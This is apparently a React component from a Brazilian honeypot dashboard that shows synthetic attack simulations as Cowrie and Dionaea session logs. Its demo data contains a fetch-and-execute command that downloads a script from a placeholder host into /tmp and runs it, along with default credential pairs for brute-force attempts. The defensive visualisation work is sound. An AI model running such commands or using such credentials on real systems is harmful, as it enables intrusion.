import { useEffect, useMemo, useState } from 'react'
import { FlaskConical, RefreshCw, SquareTerminal, AlertCircle } from 'lucide-react'
import { authFetch } from '../lib/api'
import { dataHora } from '../lib/tempo'
import { Badge, HoneypotBadge } from './AttackFeed'
import SessionTerminal from './SessionTerminal'

// Simulações recebidas da outra VM pelo Laboratório (GET /api/lab/simulations).
// Ficam em data/lab.db, separadas da coleta real. Cada uma vira um log no
// formato do honeypot (o mesmo do SessionTerminal), sempre marcado sintético.
// O texto vem da outra VM: o React o escapa e nada vira HTML.

const CENARIOS = {
  'demo-hydra':       { honeypot: 'cowrie', tipo: 'brute_force' },
  'demo-metasploit':  { honeypot: 'cowrie', tipo: 'command_injection' },
  'demo-brute-force': { honeypot: 'cowrie', tipo: 'brute_force' },
  'demo-command':     { honeypot: 'cowrie', tipo: 'command_injection' },
  'demo-port-scan':   { honeypot: 'dionaea', tipo: 'port_scan' },
}

// Linhas ilustrativas dos botões de demonstração, que não mandam texto.
const EXEMPLOS = {
  'demo-hydra': ['exemplo-1', 'exemplo-2', 'exemplo-3'].map(password => ({
    ev: 'login.failed', username: 'usuario-ficticio', password,
  })),
  'demo-metasploit': [
    { ev: 'command.input', input: '[entrada fictícia sinalizada como tentativa de injeção]' },
  ],
  'demo-brute-force': [
    { ev: 'login.failed', username: 'root', password: '123456' },
    { ev: 'login.failed', username: 'root', password: 'password' },
    { ev: 'login.failed', username: 'admin', password: 'admin' },
    { ev: 'login.failed', username: 'ubuntu', password: 'ubuntu' },
    { ev: 'login.failed', username: 'root', password: 'toor' },
  ],
  'demo-command': [
    { ev: 'login.success', username: 'root', password: 'root' },
    { ev: 'command.input', input: 'uname -a' },
    { ev: 'command.input', input: 'cat /proc/cpuinfo | grep name' },
    { ev: 'command.input', input: 'wget http://exemplo.invalid/x.sh -O /tmp/x.sh' },
    { ev: 'command.input', input: 'chmod +x /tmp/x.sh && /tmp/x.sh' },
  ],
  'demo-port-scan': [21, 23, 80, 445, 1433, 3306].map(porta => ({ porta })),
}

const SSH = { ev: 'session.connect', protocol: 'ssh', dst_port: 22 }

function eventosCowrie(sim) {
  const texto = sim.simulation?.text
  if (!texto) return [SSH, ...EXEMPLOS[sim.scenario] ?? []]
  const comandos = texto.split(/\r?\n/).map(l => l.replace(/^\s*[$#]\s?/, '').trimEnd()).filter(Boolean)
  return [SSH, { ev: 'login.success', username: 'root', password: '••••' },
    ...comandos.map(input => ({ ev: 'command.input', input }))]
}

function eventosDionaea(sim) {
  const texto = sim.simulation?.text
  const base = { protocolo: 'tcp', transporte: 'tcp', tipo: 'accept' }
  if (!texto) return (EXEMPLOS[sim.scenario] ?? []).map(e => ({ ...base, ...e }))
  return texto.split(/\r?\n/).map(l => l.trim()).filter(Boolean).map(linha => {
    const porta = linha.match(/\b(\d{1,5})\b/)?.[1]
    return { ...base, porta: porta ?? '?', descrição: linha }
  })
}

// Monta o objeto que o SessionTerminal espera de /api/attacks/{id}/log.
function montaLog(sim) {
  const cenario = CENARIOS[sim.scenario] ?? {}
  const honeypot = sim.simulation?.honeypot ?? sim.honeypot ?? cenario.honeypot ?? 'cowrie'
  const inicio = new Date(sim.ts).getTime()
  const brutos = honeypot === 'cowrie' ? eventosCowrie(sim) : eventosDionaea(sim)
  const eventos = brutos.map((e, i) => ({ ...e, t: new Date(inicio + i * 1000).toISOString() }))
  if (honeypot === 'cowrie') {
    eventos.push({ ev: 'session.closed', duration: eventos.length, t: new Date(inicio + eventos.length * 1000).toISOString() })
  }
  return {
    honeypot,
    total: eventos.length,
    eventos,
    sessao: {
      synthetic: true,
      src_ip: ip(sim.observed_source_ip),
      honeypot,
      attack_type: cenario.tipo ?? sim.scenario,
      timestamp: sim.ts,
      session_duration_s: eventos.length,
    },
  }
}

const ip = v => (!v || /^(unknown|unknow|testclient)$/i.test(v) ? 'IP indisponível' : v)

export default function AttackSimulations() {
  const [sessions, setSessions] = useState([])
  const [status, setStatus] = useState('loading')
  const [atualizando, setAtualizando] = useState(false)
  const [aberta, setAberta] = useState(null)

  useEffect(() => {
    const controller = new AbortController()
    const refresh = async () => {
      setAtualizando(true)
      try {
        const response = await authFetch('/api/lab/simulations', { signal: controller.signal })
        if (!response.ok) throw new Error('Falha ao consultar simulações')
        const data = await response.json()
        if (controller.signal.aborted) return
        setSessions(data)
        setStatus('ready')
      } catch {
        if (!controller.signal.aborted) setStatus(s => (s === 'ready' ? 'stale' : 'error'))
      } finally {
        if (!controller.signal.aborted) setAtualizando(false)
      }
    }
    refresh()
    const interval = setInterval(refresh, 5000)
    return () => {
      clearInterval(interval)
      controller.abort()
    }
  }, [])

  const logs = useMemo(() => new Map(sessions.map(s => [s.run_id, montaLog(s)])), [sessions])
  const logAberto = aberta ? logs.get(aberta) : null

  return (
    <div className="bg-surface-800 rounded-xl border border-surface-700 flex flex-col overflow-hidden">
      <div className="px-5 py-3 border-b border-surface-700 flex items-center justify-between gap-3 flex-wrap">
        <h2 className="font-semibold text-slate-200 flex items-center gap-2">
          <FlaskConical size={16} className="text-amber-300" /> Simulações recebidas
          <span className="lab-tag">Sintético</span>
        </h2>
        <span className="text-xs text-slate-400 flex items-center gap-2">
          {atualizando && <RefreshCw size={12} className="animate-spin" />}
          {status === 'loading' ? 'Carregando...' : `${sessions.length} ${sessions.length === 1 ? 'sessão' : 'sessões'} · vindas da outra VM`}
        </span>
      </div>

      {(status === 'error' || status === 'stale') && (
        <div className="notice error exp-notice" role="status">
          <AlertCircle size={16} />
          <span>{status === 'stale' ? 'Falha ao atualizar. Mostrando a última lista recebida.' : 'Não foi possível consultar as simulações.'}</span>
        </div>
      )}

      <div className="attack-table-scroll sim-table">
        {status !== 'loading' && !sessions.length ? (
          <div className="empty-state">
            <FlaskConical size={28} />
            <strong>Nenhuma simulação recebida</strong>
            <span>Envie uma pelo Laboratório da outra VM e ela aparece aqui em até 5 s.</span>
          </div>
        ) : (
          <table className="w-full text-sm">
            <thead className="sticky top-0 bg-surface-800 border-b border-surface-700">
              <tr className="text-xs text-slate-500 uppercase tracking-wider">
                <th className="px-4 py-2 text-left">Origem</th>
                <th className="px-4 py-2 text-left">Honeypot</th>
                <th className="px-4 py-2 text-left">Tipo</th>
                <th className="px-4 py-2 text-left">Cenário</th>
                <th className="px-4 py-2 text-left">Eventos</th>
                <th className="px-4 py-2 text-left">Data (Brasília)</th>
                <th className="px-4 py-2 text-left">Ação</th>
              </tr>
            </thead>
            <tbody>
              {sessions.map(s => {
                const log = logs.get(s.run_id)
                return (
                  <tr key={s.run_id} className="exp-row border-b border-surface-700/50 hover:bg-surface-700/40 transition-colors"
                    title="Clique para ver o log simulado" onClick={() => setAberta(s.run_id)}>
                    <td className="px-4 py-2 font-mono text-cyan-300 text-xs">{log.sessao.src_ip}</td>
                    <td className="px-4 py-2"><HoneypotBadge honeypot={log.honeypot} /></td>
                    <td className="px-4 py-2"><Badge type={log.sessao.attack_type} /></td>
                    <td className="px-4 py-2 text-slate-300 text-xs">
                      {s.titulo}
                      {s.mede && <p className="mt-1 text-slate-400">{s.mede}</p>}
                      {s.simulation?.text && <span className="sim-texto" title="Texto escrito no terminal de simulação">texto livre</span>}
                    </td>
                    <td className="px-4 py-2 text-slate-300 text-xs exp-num">{log.total}</td>
                    <td className="px-4 py-2 text-slate-500 text-xs">{dataHora(s.ts)}</td>
                    <td className="px-4 py-2">
                      <button className="exp-log" onClick={e => { e.stopPropagation(); setAberta(s.run_id) }}
                        aria-label={`Ver log simulado de ${s.titulo}`}>
                        <SquareTerminal size={12} /> Log
                      </button>
                    </td>
                  </tr>
                )
              })}
            </tbody>
          </table>
        )}
      </div>

      <SessionTerminal
        sessionId={logAberto ? aberta.slice(0, 8) : null}
        preloaded={logAberto}
        onClose={() => setAberta(null)}
      />
    </div>
  )
}
